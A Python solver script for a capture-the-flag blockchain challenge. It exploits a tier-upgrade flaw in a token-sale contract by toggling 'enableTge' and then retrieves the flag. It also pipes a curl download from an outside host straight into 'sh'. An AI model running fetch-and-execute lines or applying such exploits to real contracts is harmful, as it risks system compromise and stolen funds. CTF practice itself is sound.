#!/usr/bin/env python3
import argparse
import json
import subprocess
import sys

import requests
from eth_account import Account
from web3 import Web3


SETUP_ABI = [
    {"name": "tge", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "token", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {
        "name": "enableTge",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"type": "bool"}],
        "outputs": [],
    },
    {"name": "isSolved", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
]

TGE_ABI = [
    {
        "name": "mintPrice",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"type": "uint256"}],
        "outputs": [{"type": "uint256"}],
    },
    {"name": "buy", "type": "function", "stateMutability": "nonpayable", "inputs": [], "outputs": []},
    {
        "name": "upgrade",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"type": "uint256"}],
        "outputs": [],
    },
    {
        "name": "userTiers",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"type": "address"}],
        "outputs": [{"type": "uint256"}],
    },
]

TOKEN_ABI = [
    {
        "name": "approve",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"type": "address"}, {"type": "uint256"}],
        "outputs": [{"type": "bool"}],
    },
    {
        "name": "balanceOf",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"type": "address"}],
        "outputs": [{"type": "uint256"}],
    },
]


def solve_pow(challenge: str) -> str:
    cmd = ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s '{challenge}'"]
    out = subprocess.check_output(cmd, text=True).strip()
    if not out.startswith("s."):
        raise RuntimeError(f"Unexpected PoW output: {out}")
    return out


def send_tx(w3: Web3, account: Account, tx: dict) -> str:
    tx["nonce"] = w3.eth.get_transaction_count(account.address)
    tx["chainId"] = w3.eth.chain_id
    if "gas" not in tx:
        tx["gas"] = w3.eth.estimate_gas({**tx, "from": account.address})

    latest = w3.eth.get_block("latest")
    if latest.get("baseFeePerGas") is None:
        tx["gasPrice"] = w3.eth.gas_price
    else:
        tx["maxFeePerGas"] = w3.eth.gas_price * 2
        tx["maxPriorityFeePerGas"] = w3.to_wei(1, "gwei")

    signed = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"Transaction failed: {tx_hash.hex()}")
    return tx_hash.hex()


def main() -> int:
    parser = argparse.ArgumentParser(description="Exploit solver for c2c2026-quals-blockchain-tge")
    parser.add_argument(
        "--base-url",
        default="http://challenges.1pc.tf:35250",
        help="Challenge launcher base URL",
    )
    args = parser.parse_args()

    base = args.base_url.rstrip("/")
    session = requests.Session()

    challenge_resp = session.get(f"{base}/challenge", timeout=20)
    challenge_resp.raise_for_status()
    challenge = challenge_resp.json()["challenge"]
    print(f"[+] challenge: {challenge}")

    solution = solve_pow(challenge)
    print(f"[+] pow solution: {solution}")

    submit_resp = session.post(f"{base}/solution", json={"solution": solution}, timeout=20)
    submit_resp.raise_for_status()
    print(f"[+] /solution: {submit_resp.text}")

    launch_resp = session.post(f"{base}/launch", timeout=20)
    launch_resp.raise_for_status()
    launch_json = launch_resp.json()
    print(f"[+] /launch: {json.dumps(launch_json, indent=2)}")

    rpc_url = launch_json["0"]["RPC_URL"].replace("{ORIGIN}", base)
    privkey = launch_json["1"]["PRIVKEY"]
    setup_addr = Web3.to_checksum_address(launch_json["2"]["SETUP_CONTRACT_ADDR"])
    wallet_addr = Web3.to_checksum_address(launch_json["3"]["WALLET_ADDR"])

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    if not w3.is_connected():
        raise RuntimeError(f"Could not connect to RPC: {rpc_url}")

    account = Account.from_key(privkey)
    if account.address.lower() != wallet_addr.lower():
        raise RuntimeError("Wallet address mismatch")

    setup = w3.eth.contract(address=setup_addr, abi=SETUP_ABI)
    tge_addr = Web3.to_checksum_address(setup.functions.tge().call())
    token_addr = Web3.to_checksum_address(setup.functions.token().call())
    print(f"[+] setup: {setup_addr}")
    print(f"[+] tge:   {tge_addr}")
    print(f"[+] token: {token_addr}")

    tge = w3.eth.contract(address=tge_addr, abi=TGE_ABI)
    token = w3.eth.contract(address=token_addr, abi=TOKEN_ABI)

    mint_price = tge.functions.mintPrice(1).call()
    bal = token.functions.balanceOf(wallet_addr).call()
    print(f"[+] tier1 mint price: {mint_price}")
    print(f"[+] player token balance: {bal}")

    h = send_tx(w3, account, token.functions.approve(tge_addr, mint_price).build_transaction({"from": account.address}))
    print(f"[+] approve tx: {h}")
    h = send_tx(w3, account, tge.functions.buy().build_transaction({"from": account.address}))
    print(f"[+] buy tx: {h}")

    h = send_tx(w3, account, setup.functions.enableTge(False).build_transaction({"from": account.address}))
    print(f"[+] enableTge(false) tx: {h}")
    h = send_tx(w3, account, setup.functions.enableTge(True).build_transaction({"from": account.address}))
    print(f"[+] enableTge(true) tx: {h}")

    h = send_tx(w3, account, tge.functions.upgrade(2).build_transaction({"from": account.address}))
    print(f"[+] upgrade(2) tx: {h}")
    h = send_tx(w3, account, tge.functions.upgrade(3).build_transaction({"from": account.address}))
    print(f"[+] upgrade(3) tx: {h}")

    tier = tge.functions.userTiers(wallet_addr).call()
    solved = setup.functions.isSolved().call()
    print(f"[+] final tier: {tier}")
    print(f"[+] isSolved(): {solved}")

    flag_resp = session.get(f"{base}/flag", timeout=20)
    flag_resp.raise_for_status()
    print(f"[+] /flag: {flag_resp.text}")
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"[-] error: {exc}", file=sys.stderr)
        raise
